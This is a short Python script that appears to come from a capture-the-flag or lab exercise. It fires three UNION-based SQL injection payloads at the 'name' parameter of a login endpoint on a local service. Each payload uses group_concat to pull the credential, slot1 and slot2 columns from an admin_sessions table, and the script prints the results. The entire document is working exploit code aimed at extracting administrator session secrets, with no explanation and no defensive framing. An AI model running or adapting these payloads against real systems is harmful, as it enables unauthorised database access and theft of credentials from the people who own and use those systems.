import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# admin_sessions has slot1, slot2, credential - need to dump them
# Try subquery approach
n = "' UNION SELECT (SELECT group_concat(credential) FROM admin_sessions)--"
url = f"{base}/api/login?user={quote('test')}&name={quote(n)}"
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"credential: {body!r}")
except Exception as e:
    print(f"ERROR credential: {e}")

n = "' UNION SELECT (SELECT group_concat(slot1) FROM admin_sessions)--"
url = f"{base}/api/login?user={quote('test')}&name={quote(n)}"
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"slot1: {body!r}")
except Exception as e:
    print(f"ERROR slot1: {e}")

n = "' UNION SELECT (SELECT group_concat(slot2) FROM admin_sessions)--"
url = f"{base}/api/login?user={quote('test')}&name={quote(n)}"
try:
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    print(f"slot2: {body!r}")
except Exception as e:
    print(f"ERROR slot2: {e}")

